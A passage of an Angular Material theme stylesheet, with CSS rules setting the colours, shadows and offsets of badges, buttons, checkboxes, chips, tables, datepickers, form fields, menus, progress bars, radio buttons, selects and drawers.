      width: 28px;
      height: 28px;
      line-height: 28px
    }

    .mat-badge-large.mat-badge-above .mat-badge-content {
      top: -14px
    }

    .mat-badge-large.mat-badge-below .mat-badge-content {
      bottom: -14px
    }

    .mat-badge-large.mat-badge-before .mat-badge-content {
      left: -28px
    }

    [dir=rtl] .mat-badge-large.mat-badge-before .mat-badge-content {
      left: auto;
      right: -28px
    }

    .mat-badge-large.mat-badge-after .mat-badge-content {
      right: -28px
    }

    [dir=rtl] .mat-badge-large.mat-badge-after .mat-badge-content {
      right: auto;
      left: -28px
    }

    .mat-badge-large.mat-badge-overlap.mat-badge-before .mat-badge-content {
      left: -14px
    }

    [dir=rtl] .mat-badge-large.mat-badge-overlap.mat-badge-before .mat-badge-content {
      left: auto;
      right: -14px
    }

    .mat-badge-large.mat-badge-overlap.mat-badge-after .mat-badge-content {
      right: -14px
    }

    [dir=rtl] .mat-badge-large.mat-badge-overlap.mat-badge-after .mat-badge-content {
      right: auto;
      left: -14px
    }

    .mat-bottom-sheet-container {
      box-shadow: 0 8px 10px -5px rgba(0, 0, 0, .2), 0 16px 24px 2px rgba(0, 0, 0, .14), 0 6px 30px 5px rgba(0, 0, 0, .12);
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-button,
    .mat-icon-button,
    .mat-stroked-button {
      color: inherit;
      background: 0 0
    }

    .mat-button.mat-primary,
    .mat-icon-button.mat-primary,
    .mat-stroked-button.mat-primary {
      color: #084192
    }

    .mat-button.mat-accent,
    .mat-icon-button.mat-accent,
    .mat-stroked-button.mat-accent {
      color: #afc6ff
    }

    .mat-button.mat-warn,
    .mat-icon-button.mat-warn,
    .mat-stroked-button.mat-warn {
      color: #f44336
    }

    .mat-button.mat-accent[disabled],
    .mat-button.mat-primary[disabled],
    .mat-button.mat-warn[disabled],
    .mat-button[disabled][disabled],
    .mat-icon-button.mat-accent[disabled],
    .mat-icon-button.mat-primary[disabled],
    .mat-icon-button.mat-warn[disabled],
    .mat-icon-button[disabled][disabled],
    .mat-stroked-button.mat-accent[disabled],
    .mat-stroked-button.mat-primary[disabled],
    .mat-stroked-button.mat-warn[disabled],
    .mat-stroked-button[disabled][disabled] {
      color: rgba(0, 0, 0, .26)
    }

    .mat-button.mat-primary .mat-button-focus-overlay,
    .mat-icon-button.mat-primary .mat-button-focus-overlay,
    .mat-stroked-button.mat-primary .mat-button-focus-overlay {
      background-color: #084192
    }

    .mat-button.mat-accent .mat-button-focus-overlay,
    .mat-icon-button.mat-accent .mat-button-focus-overlay,
    .mat-stroked-button.mat-accent .mat-button-focus-overlay {
      background-color: #afc6ff
    }

    .mat-button.mat-warn .mat-button-focus-overlay,
    .mat-icon-button.mat-warn .mat-button-focus-overlay,
    .mat-stroked-button.mat-warn .mat-button-focus-overlay {
      background-color: #f44336
    }

    .mat-button[disabled] .mat-button-focus-overlay,
    .mat-icon-button[disabled] .mat-button-focus-overlay,
    .mat-stroked-button[disabled] .mat-button-focus-overlay {
      background-color: transparent
    }

    .mat-button .mat-ripple-element,
    .mat-icon-button .mat-ripple-element,
    .mat-stroked-button .mat-ripple-element {
      opacity: .1;
      background-color: currentColor
    }

    .mat-button-focus-overlay {
      background: #000
    }

    .mat-stroked-button:not([disabled]) {
      border-color: rgba(0, 0, 0, .12)
    }

    .mat-fab,
    .mat-flat-button,
    .mat-mini-fab,
    .mat-raised-button {
      color: rgba(0, 0, 0, .87);
      background-color: #fff
    }

    .mat-fab.mat-primary,
    .mat-flat-button.mat-primary,
    .mat-mini-fab.mat-primary,
    .mat-raised-button.mat-primary {
      color: #fff;
      background-color: #084192
    }

    .mat-fab.mat-accent,
    .mat-flat-button.mat-accent,
    .mat-mini-fab.mat-accent,
    .mat-raised-button.mat-accent {
      color: #000;
      background-color: #afc6ff
    }

    .mat-fab.mat-warn,
    .mat-flat-button.mat-warn,
    .mat-mini-fab.mat-warn,
    .mat-raised-button.mat-warn {
      color: #fff;
      background-color: #f44336
    }

    .mat-fab.mat-accent[disabled],
    .mat-fab.mat-primary[disabled],
    .mat-fab.mat-warn[disabled],
    .mat-fab[disabled][disabled],
    .mat-flat-button.mat-accent[disabled],
    .mat-flat-button.mat-primary[disabled],
    .mat-flat-button.mat-warn[disabled],
    .mat-flat-button[disabled][disabled],
    .mat-mini-fab.mat-accent[disabled],
    .mat-mini-fab.mat-primary[disabled],
    .mat-mini-fab.mat-warn[disabled],
    .mat-mini-fab[disabled][disabled],
    .mat-raised-button.mat-accent[disabled],
    .mat-raised-button.mat-primary[disabled],
    .mat-raised-button.mat-warn[disabled],
    .mat-raised-button[disabled][disabled] {
      color: rgba(0, 0, 0, .26);
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-fab.mat-primary .mat-ripple-element,
    .mat-flat-button.mat-primary .mat-ripple-element,
    .mat-mini-fab.mat-primary .mat-ripple-element,
    .mat-raised-button.mat-primary .mat-ripple-element {
      background-color: rgba(255, 255, 255, .1)
    }

    .mat-fab.mat-accent .mat-ripple-element,
    .mat-flat-button.mat-accent .mat-ripple-element,
    .mat-mini-fab.mat-accent .mat-ripple-element,
    .mat-raised-button.mat-accent .mat-ripple-element {
      background-color: rgba(0, 0, 0, .1)
    }

    .mat-fab.mat-warn .mat-ripple-element,
    .mat-flat-button.mat-warn .mat-ripple-element,
    .mat-mini-fab.mat-warn .mat-ripple-element,
    .mat-raised-button.mat-warn .mat-ripple-element {
      background-color: rgba(255, 255, 255, .1)
    }

    .mat-flat-button:not([class*=mat-elevation-z]),
    .mat-stroked-button:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-raised-button:not([class*=mat-elevation-z]) {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-raised-button:not([disabled]):active:not([class*=mat-elevation-z]) {
      box-shadow: 0 5px 5px -3px rgba(0, 0, 0, .2), 0 8px 10px 1px rgba(0, 0, 0, .14), 0 3px 14px 2px rgba(0, 0, 0, .12)
    }

    .mat-raised-button[disabled]:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-fab:not([class*=mat-elevation-z]),
    .mat-mini-fab:not([class*=mat-elevation-z]) {
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 6px 10px 0 rgba(0, 0, 0, .14), 0 1px 18px 0 rgba(0, 0, 0, .12)
    }

    .mat-fab:not([disabled]):active:not([class*=mat-elevation-z]),
    .mat-mini-fab:not([disabled]):active:not([class*=mat-elevation-z]) {
      box-shadow: 0 7px 8px -4px rgba(0, 0, 0, .2), 0 12px 17px 2px rgba(0, 0, 0, .14), 0 5px 22px 4px rgba(0, 0, 0, .12)
    }

    .mat-fab[disabled]:not([class*=mat-elevation-z]),
    .mat-mini-fab[disabled]:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-group,
    .mat-button-toggle-standalone {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-group-appearance-standard,
    .mat-button-toggle-standalone.mat-button-toggle-appearance-standard {
      box-shadow: none;
      border: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-button-toggle {
      color: rgba(0, 0, 0, .38)
    }

    .mat-button-toggle .mat-button-toggle-focus-overlay {
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-appearance-standard {
      color: rgba(0, 0, 0, .87);
      background: #fff
    }

    .mat-button-toggle-appearance-standard .mat-button-toggle-focus-overlay {
      background-color: #000
    }

    .mat-button-toggle-group-appearance-standard .mat-button-toggle+.mat-button-toggle {
      border-left: 1px solid rgba(0, 0, 0, .12)
    }

    [dir=rtl] .mat-button-toggle-group-appearance-standard .mat-button-toggle+.mat-button-toggle {
      border-left: none;
      border-right: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-group-appearance-standard.mat-button-toggle-vertical .mat-button-toggle+.mat-button-toggle {
      border-left: none;
      border-right: none;
      border-top: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-checked {
      background-color: #e0e0e0;
      color: rgba(0, 0, 0, .54)
    }

    .mat-button-toggle-checked.mat-button-toggle-appearance-standard {
      color: rgba(0, 0, 0, .87)
    }

    .mat-button-toggle-disabled {
      color: rgba(0, 0, 0, .26);
      background-color: #eee
    }

    .mat-button-toggle-disabled.mat-button-toggle-appearance-standard {
      background: #fff
    }

    .mat-button-toggle-disabled.mat-button-toggle-checked {
      background-color: #bdbdbd
    }

    .mat-card {
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-card:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 1px -1px rgba(0, 0, 0, .2), 0 1px 1px 0 rgba(0, 0, 0, .14), 0 1px 3px 0 rgba(0, 0, 0, .12)
    }

    .mat-card.mat-card-flat:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-card-subtitle {
      color: rgba(0, 0, 0, .54)
    }

    .mat-checkbox-frame {
      border-color: rgba(0, 0, 0, .54)
    }

    .mat-checkbox-checkmark {
      fill: #fafafa
    }

    .mat-checkbox-checkmark-path {
      stroke: #fafafa !important
    }

    @media (-ms-high-contrast:black-on-white) {
      .mat-checkbox-checkmark-path {
        stroke: #000 !important
      }
    }

    .mat-checkbox-mixedmark {
      background-color: #fafafa
    }

    .mat-checkbox-checked.mat-primary .mat-checkbox-background,
    .mat-checkbox-indeterminate.mat-primary .mat-checkbox-background {
      background-color: #084192
    }

    .mat-checkbox-checked.mat-accent .mat-checkbox-background,
    .mat-checkbox-indeterminate.mat-accent .mat-checkbox-background {
      background-color: #afc6ff
    }

    .mat-checkbox-checked.mat-warn .mat-checkbox-background,
    .mat-checkbox-indeterminate.mat-warn .mat-checkbox-background {
      background-color: #f44336
    }

    .mat-checkbox-disabled.mat-checkbox-checked .mat-checkbox-background,
    .mat-checkbox-disabled.mat-checkbox-indeterminate .mat-checkbox-background {
      background-color: #b0b0b0
    }

    .mat-checkbox-disabled:not(.mat-checkbox-checked) .mat-checkbox-frame {
      border-color: #b0b0b0
    }

    .mat-checkbox-disabled .mat-checkbox-label {
      color: rgba(0, 0, 0, .54)
    }

    @media (-ms-high-contrast:active) {
      .mat-checkbox-background {
        background: 0 0
      }
    }

    .mat-checkbox:not(.mat-checkbox-disabled).mat-primary .mat-checkbox-ripple .mat-ripple-element {
      background-color: #084192
    }

    .mat-checkbox:not(.mat-checkbox-disabled).mat-accent .mat-checkbox-ripple .mat-ripple-element {
      background-color: #afc6ff
    }

    .mat-checkbox:not(.mat-checkbox-disabled).mat-warn .mat-checkbox-ripple .mat-ripple-element {
      background-color: #f44336
    }

    .mat-chip.mat-standard-chip {
      background-color: #e0e0e0;
      color: rgba(0, 0, 0, .87)
    }

    .mat-chip.mat-standard-chip .mat-chip-remove {
      color: rgba(0, 0, 0, .87);
      opacity: .4
    }

    .mat-chip.mat-standard-chip:not(.mat-chip-disabled):active {
      box-shadow: 0 3px 3px -2px rgba(0, 0, 0, .2), 0 3px 4px 0 rgba(0, 0, 0, .14), 0 1px 8px 0 rgba(0, 0, 0, .12)
    }

    .mat-chip.mat-standard-chip:not(.mat-chip-disabled) .mat-chip-remove:hover {
      opacity: .54
    }

    .mat-chip.mat-standard-chip.mat-chip-disabled {
      opacity: .4
    }

    .mat-chip.mat-standard-chip::after {
      background: #000
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-primary {
      background-color: #084192;
      color: #fff
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-primary .mat-chip-remove {
      color: #fff;
      opacity: .4
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-primary .mat-ripple-element {
      background: rgba(255, 255, 255, .1)
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-warn {
      background-color: #f44336;
      color: #fff
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-warn .mat-chip-remove {
      color: #fff;
      opacity: .4
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-warn .mat-ripple-element {
      background: rgba(255, 255, 255, .1)
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-accent {
      background-color: #afc6ff;
      color: #000
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-accent .mat-chip-remove {
      color: #000;
      opacity: .4
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-accent .mat-ripple-element {
      background: rgba(0, 0, 0, .1)
    }

    .mat-table {
      background: #fff
    }

    .mat-table tbody,
    .mat-table tfoot,
    .mat-table thead,
    .mat-table-sticky,
    [mat-footer-row],
    [mat-header-row],
    [mat-row],
    mat-footer-row,
    mat-header-row,
    mat-row {
      background: inherit
    }

    mat-footer-row,
    mat-header-row,
    mat-row,
    td.mat-cell,
    td.mat-footer-cell,
    th.mat-header-cell {
      border-bottom-color: rgba(0, 0, 0, .12)
    }

    .mat-header-cell {
      color: rgba(0, 0, 0, .54)
    }

    .mat-cell,
    .mat-footer-cell {
      color: rgba(0, 0, 0, .87)
    }

    .mat-calendar-arrow {
      border-top-color: rgba(0, 0, 0, .54)
    }

    .mat-datepicker-content .mat-calendar-next-button,
    .mat-datepicker-content .mat-calendar-previous-button,
    .mat-datepicker-toggle {
      color: rgba(0, 0, 0, .54)
    }

    .mat-calendar-table-header {
      color: rgba(0, 0, 0, .38)
    }

    .mat-calendar-table-header-divider::after {
      background: rgba(0, 0, 0, .12)
    }

    .mat-calendar-body-label {
      color: rgba(0, 0, 0, .54)
    }

    .mat-calendar-body-cell-content {
      color: rgba(0, 0, 0, .87);
      border-color: transparent
    }

    .mat-calendar-body-disabled>.mat-calendar-body-cell-content:not(.mat-calendar-body-selected) {
      color: rgba(0, 0, 0, .38)
    }

    .cdk-keyboard-focused .mat-calendar-body-active>.mat-calendar-body-cell-content:not(.mat-calendar-body-selected),
    .cdk-program-focused .mat-calendar-body-active>.mat-calendar-body-cell-content:not(.mat-calendar-body-selected),
    .mat-calendar-body-cell:not(.mat-calendar-body-disabled):hover>.mat-calendar-body-cell-content:not(.mat-calendar-body-selected) {
      background-color: rgba(0, 0, 0, .04)
    }

    .mat-calendar-body-today:not(.mat-calendar-body-selected) {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-calendar-body-disabled>.mat-calendar-body-today:not(.mat-calendar-body-selected) {
      border-color: rgba(0, 0, 0, .18)
    }

    .mat-calendar-body-selected {
      background-color: #084192;
      color: #fff
    }

    .mat-calendar-body-disabled>.mat-calendar-body-selected {
      background-color: rgba(8, 65, 146, .4)
    }

    .mat-calendar-body-today.mat-calendar-body-selected {
      box-shadow: inset 0 0 0 1px #fff
    }

    .mat-datepicker-content {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12);
      background-color: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-datepicker-content.mat-accent .mat-calendar-body-selected {
      background-color: #afc6ff;
      color: #000
    }

    .mat-datepicker-content.mat-accent .mat-calendar-body-disabled>.mat-calendar-body-selected {
      background-color: rgba(175, 198, 255, .4)
    }

    .mat-datepicker-content.mat-accent .mat-calendar-body-today.mat-calendar-body-selected {
      box-shadow: inset 0 0 0 1px #000
    }

    .mat-datepicker-content.mat-warn .mat-calendar-body-selected {
      background-color: #f44336;
      color: #fff
    }

    .mat-datepicker-content.mat-warn .mat-calendar-body-disabled>.mat-calendar-body-selected {
      background-color: rgba(244, 67, 54, .4)
    }

    .mat-datepicker-content.mat-warn .mat-calendar-body-today.mat-calendar-body-selected {
      box-shadow: inset 0 0 0 1px #fff
    }

    .mat-datepicker-content-touch {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-datepicker-toggle-active {
      color: #084192
    }

    .mat-datepicker-toggle-active.mat-accent {
      color: #afc6ff
    }

    .mat-datepicker-toggle-active.mat-warn {
      color: #f44336
    }

    .mat-dialog-container {
      box-shadow: 0 11px 15px -7px rgba(0, 0, 0, .2), 0 24px 38px 3px rgba(0, 0, 0, .14), 0 9px 46px 8px rgba(0, 0, 0, .12);
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-divider {
      border-top-color: rgba(0, 0, 0, .12)
    }

    .mat-divider-vertical {
      border-right-color: rgba(0, 0, 0, .12)
    }

    .mat-expansion-panel {
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-expansion-panel:not([class*=mat-elevation-z]) {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-action-row {
      border-top-color: rgba(0, 0, 0, .12)
    }

    .mat-expansion-panel:not(.mat-expanded) .mat-expansion-panel-header:not([aria-disabled=true]).cdk-keyboard-focused,
    .mat-expansion-panel:not(.mat-expanded) .mat-expansion-panel-header:not([aria-disabled=true]).cdk-program-focused,
    .mat-expansion-panel:not(.mat-expanded) .mat-expansion-panel-header:not([aria-disabled=true]):hover {
      background: rgba(0, 0, 0, .04)
    }

    @media (hover:none) {
      .mat-expansion-panel:not(.mat-expanded):not([aria-disabled=true]) .mat-expansion-panel-header:hover {
        background: #fff
      }
    }

    .mat-expansion-panel-header-title {
      color: rgba(0, 0, 0, .87)
    }

    .mat-expansion-indicator::after,
    .mat-expansion-panel-header-description {
      color: rgba(0, 0, 0, .54)
    }

    .mat-expansion-panel-header[aria-disabled=true] {
      color: rgba(0, 0, 0, .26)
    }

    .mat-expansion-panel-header[aria-disabled=true] .mat-expansion-panel-header-description,
    .mat-expansion-panel-header[aria-disabled=true] .mat-expansion-panel-header-title {
      color: inherit
    }

    .mat-form-field-label,
    .mat-hint {
      color: rgba(0, 0, 0, .6)
    }

    .mat-form-field.mat-focused .mat-form-field-label {
      color: #084192
    }

    .mat-form-field.mat-focused .mat-form-field-label.mat-accent {
      color: #afc6ff
    }

    .mat-form-field.mat-focused .mat-form-field-label.mat-warn {
      color: #f44336
    }

    .mat-focused .mat-form-field-required-marker {
      color: #afc6ff
    }

    .mat-form-field-ripple {
      background-color: rgba(0, 0, 0, .87)
    }

    .mat-form-field.mat-focused .mat-form-field-ripple {
      background-color: #084192
    }

    .mat-form-field.mat-focused .mat-form-field-ripple.mat-accent {
      background-color: #afc6ff
    }

    .mat-form-field.mat-focused .mat-form-field-ripple.mat-warn {
      background-color: #f44336
    }

    .mat-form-field-type-mat-native-select.mat-focused:not(.mat-form-field-invalid) .mat-form-field-infix::after {
      color: #084192
    }

    .mat-form-field-type-mat-native-select.mat-focused:not(.mat-form-field-invalid).mat-accent .mat-form-field-infix::after {
      color: #afc6ff
    }

    .mat-form-field-type-mat-native-select.mat-focused:not(.mat-form-field-invalid).mat-warn .mat-form-field-infix::after,
    .mat-form-field.mat-form-field-invalid .mat-form-field-label,
    .mat-form-field.mat-form-field-invalid .mat-form-field-label .mat-form-field-required-marker,
    .mat-form-field.mat-form-field-invalid .mat-form-field-label.mat-accent {
      color: #f44336
    }

    .mat-form-field.mat-form-field-invalid .mat-form-field-ripple,
    .mat-form-field.mat-form-field-invalid .mat-form-field-ripple.mat-accent {
      background-color: #f44336
    }

    .mat-error {
      color: #f44336
    }

    .mat-form-field-appearance-legacy .mat-form-field-label,
    .mat-form-field-appearance-legacy .mat-hint {
      color: rgba(0, 0, 0, .54)
    }

    .mat-form-field-appearance-legacy .mat-form-field-underline {
      bottom: 1.25em;
      background-color: rgba(0, 0, 0, .42)
    }

    .mat-form-field-appearance-legacy.mat-form-field-disabled .mat-form-field-underline {
      background-image: linear-gradient(to right, rgba(0, 0, 0, .42) 0, rgba(0, 0, 0, .42) 33%, transparent 0);
      background-size: 4px 100%;
      background-repeat: repeat-x
    }

    .mat-form-field-appearance-standard .mat-form-field-underline {
      background-color: rgba(0, 0, 0, .42)
    }

    .mat-form-field-appearance-standard.mat-form-field-disabled .mat-form-field-underline {
      background-image: linear-gradient(to right, rgba(0, 0, 0, .42) 0, rgba(0, 0, 0, .42) 33%, transparent 0);
      background-size: 4px 100%;
      background-repeat: repeat-x
    }

    .mat-form-field-appearance-fill .mat-form-field-flex {
      background-color: rgba(0, 0, 0, .04)
    }

    .mat-form-field-appearance-fill.mat-form-field-disabled .mat-form-field-flex {
      background-color: rgba(0, 0, 0, .02)
    }

    .mat-form-field-appearance-fill .mat-form-field-underline::before {
      background-color: rgba(0, 0, 0, .42)
    }

    .mat-form-field-appearance-fill.mat-form-field-disabled .mat-form-field-label {
      color: rgba(0, 0, 0, .38)
    }

    .mat-form-field-appearance-fill.mat-form-field-disabled .mat-form-field-underline::before {
      background-color: transparent
    }

    .mat-form-field-appearance-outline .mat-form-field-outline {
      color: rgba(0, 0, 0, .12)
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-thick {
      color: rgba(0, 0, 0, .87)
    }

    .mat-form-field-appearance-outline.mat-focused .mat-form-field-outline-thick {
      color: #084192
    }

    .mat-form-field-appearance-outline.mat-focused.mat-accent .mat-form-field-outline-thick {
      color: #afc6ff
    }

    .mat-form-field-appearance-outline.mat-focused.mat-warn .mat-form-field-outline-thick,
    .mat-form-field-appearance-outline.mat-form-field-invalid.mat-form-field-invalid .mat-form-field-outline-thick {
      color: #f44336
    }

    .mat-form-field-appearance-outline.mat-form-field-disabled .mat-form-field-label {
      color: rgba(0, 0, 0, .38)
    }

    .mat-form-field-appearance-outline.mat-form-field-disabled .mat-form-field-outline {
      color: rgba(0, 0, 0, .06)
    }

    .mat-icon.mat-primary {
      color: #084192
    }

    .mat-icon.mat-accent {
      color: #afc6ff
    }

    .mat-icon.mat-warn {
      color: #f44336
    }

    .mat-form-field-type-mat-native-select .mat-form-field-infix::after {
      color: rgba(0, 0, 0, .54)
    }

    .mat-form-field-type-mat-native-select.mat-form-field-disabled .mat-form-field-infix::after,
    .mat-input-element:disabled {
      color: rgba(0, 0, 0, .38)
    }

    .mat-input-element {
      caret-color: #084192
    }

    .mat-input-element::-ms-input-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element::placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element::-moz-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element::-webkit-input-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-input-element:-ms-input-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-accent .mat-input-element {
      caret-color: #afc6ff
    }

    .mat-form-field-invalid .mat-input-element,
    .mat-warn .mat-input-element {
      caret-color: #f44336
    }

    .mat-form-field-type-mat-native-select.mat-form-field-invalid .mat-form-field-infix::after {
      color: #f44336
    }

    .mat-list-base .mat-list-item,
    .mat-list-base .mat-list-option {
      color: rgba(0, 0, 0, .87)
    }

    .mat-list-base .mat-subheader {
      font-family: Lato;
      font-size: 14px;
      font-weight: 500;
      color: rgba(0, 0, 0, .54)
    }

    .mat-list-item-disabled {
      background-color: #eee
    }

    .mat-action-list .mat-list-item:focus,
    .mat-action-list .mat-list-item:hover,
    .mat-list-option:focus,
    .mat-list-option:hover,
    .mat-nav-list .mat-list-item:focus,
    .mat-nav-list .mat-list-item:hover {
      background: rgba(0, 0, 0, .04)
    }

    .mat-menu-panel {
      background: #fff
    }

    .mat-menu-panel:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-menu-item {
      background: 0 0;
      color: rgba(0, 0, 0, .87)
    }

    .mat-menu-item[disabled],
    .mat-menu-item[disabled]::after {
      color: rgba(0, 0, 0, .38)
    }

    .mat-menu-item .mat-icon-no-color,
    .mat-menu-item-submenu-trigger::after {
      color: rgba(0, 0, 0, .54)
    }

    .mat-menu-item-highlighted:not([disabled]),
    .mat-menu-item.cdk-keyboard-focused:not([disabled]),
    .mat-menu-item.cdk-program-focused:not([disabled]),
    .mat-menu-item:hover:not([disabled]) {
      background: rgba(0, 0, 0, .04)
    }

    .mat-paginator {
      background: #fff
    }

    .mat-paginator,
    .mat-paginator-page-size .mat-select-trigger {
      color: rgba(0, 0, 0, .54)
    }

    .mat-paginator-decrement,
    .mat-paginator-increment {
      border-top: 2px solid rgba(0, 0, 0, .54);
      border-right: 2px solid rgba(0, 0, 0, .54)
    }

    .mat-paginator-first,
    .mat-paginator-last {
      border-top: 2px solid rgba(0, 0, 0, .54)
    }

    .mat-icon-button[disabled] .mat-paginator-decrement,
    .mat-icon-button[disabled] .mat-paginator-first,
    .mat-icon-button[disabled] .mat-paginator-increment,
    .mat-icon-button[disabled] .mat-paginator-last {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-progress-bar-background {
      fill: #afc6ff
    }

    .mat-progress-bar-buffer {
      background-color: #afc6ff
    }

    .mat-progress-bar-fill::after {
      background-color: #084192
    }

    .mat-progress-bar.mat-accent .mat-progress-bar-background {
      fill: #084192
    }

    .mat-progress-bar.mat-accent .mat-progress-bar-buffer {
      background-color: #084192
    }

    .mat-progress-bar.mat-accent .mat-progress-bar-fill::after {
      background-color: #afc6ff
    }

    .mat-progress-bar.mat-warn .mat-progress-bar-background {
      fill: #ffcdd2
    }

    .mat-progress-bar.mat-warn .mat-progress-bar-buffer {
      background-color: #ffcdd2
    }

    .mat-progress-bar.mat-warn .mat-progress-bar-fill::after {
      background-color: #f44336
    }

    .mat-progress-spinner circle,
    .mat-spinner circle {
      stroke: #084192
    }

    .mat-progress-spinner.mat-accent circle,
    .mat-spinner.mat-accent circle {
      stroke: #afc6ff
    }

    .mat-progress-spinner.mat-warn circle,
    .mat-spinner.mat-warn circle {
      stroke: #f44336
    }

    .mat-radio-outer-circle {
      border-color: rgba(0, 0, 0, .54)
    }

    .mat-radio-button.mat-primary.mat-radio-checked .mat-radio-outer-circle {
      border-color: #084192
    }

    .mat-radio-button.mat-primary .mat-radio-inner-circle,
    .mat-radio-button.mat-primary .mat-radio-ripple .mat-ripple-element:not(.mat-radio-persistent-ripple),
    .mat-radio-button.mat-primary.mat-radio-checked .mat-radio-persistent-ripple,
    .mat-radio-button.mat-primary:active .mat-radio-persistent-ripple {
      background-color: #084192
    }

    .mat-radio-button.mat-accent.mat-radio-checked .mat-radio-outer-circle {
      border-color: #afc6ff
    }

    .mat-radio-button.mat-accent .mat-radio-inner-circle,
    .mat-radio-button.mat-accent .mat-radio-ripple .mat-ripple-element:not(.mat-radio-persistent-ripple),
    .mat-radio-button.mat-accent.mat-radio-checked .mat-radio-persistent-ripple,
    .mat-radio-button.mat-accent:active .mat-radio-persistent-ripple {
      background-color: #afc6ff
    }

    .mat-radio-button.mat-warn.mat-radio-checked .mat-radio-outer-circle {
      border-color: #f44336
    }

    .mat-radio-button.mat-warn .mat-radio-inner-circle,
    .mat-radio-button.mat-warn .mat-radio-ripple .mat-ripple-element:not(.mat-radio-persistent-ripple),
    .mat-radio-button.mat-warn.mat-radio-checked .mat-radio-persistent-ripple,
    .mat-radio-button.mat-warn:active .mat-radio-persistent-ripple {
      background-color: #f44336
    }

    .mat-radio-button.mat-radio-disabled .mat-radio-outer-circle,
    .mat-radio-button.mat-radio-disabled.mat-radio-checked .mat-radio-outer-circle {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-radio-button.mat-radio-disabled .mat-radio-inner-circle,
    .mat-radio-button.mat-radio-disabled .mat-radio-ripple .mat-ripple-element {
      background-color: rgba(0, 0, 0, .38)
    }

    .mat-radio-button.mat-radio-disabled .mat-radio-label-content {
      color: rgba(0, 0, 0, .38)
    }

    .mat-radio-button .mat-ripple-element {
      background-color: #000
    }

    .mat-select-value {
      color: rgba(0, 0, 0, .87)
    }

    .mat-select-placeholder {
      color: rgba(0, 0, 0, .42)
    }

    .mat-select-disabled .mat-select-value {
      color: rgba(0, 0, 0, .38)
    }

    .mat-select-arrow {
      color: rgba(0, 0, 0, .54)
    }

    .mat-select-panel {
      background: #fff
    }

    .mat-select-panel:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-select-panel .mat-option.mat-selected:not(.mat-option-multiple) {
      background: rgba(0, 0, 0, .12)
    }

    .mat-form-field.mat-focused.mat-primary .mat-select-arrow {
      color: #084192
    }

    .mat-form-field.mat-focused.mat-accent .mat-select-arrow {
      color: #afc6ff
    }

    .mat-form-field .mat-select.mat-select-invalid .mat-select-arrow,
    .mat-form-field.mat-focused.mat-warn .mat-select-arrow {
      color: #f44336
    }

    .mat-form-field .mat-select.mat-select-disabled .mat-select-arrow {
      color: rgba(0, 0, 0, .38)
    }

    .mat-drawer-container {
      background-color: #fafafa;
      color: rgba(0, 0, 0, .87)
    }

    .mat-drawer {
      background-color: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-drawer.mat-drawer-push {
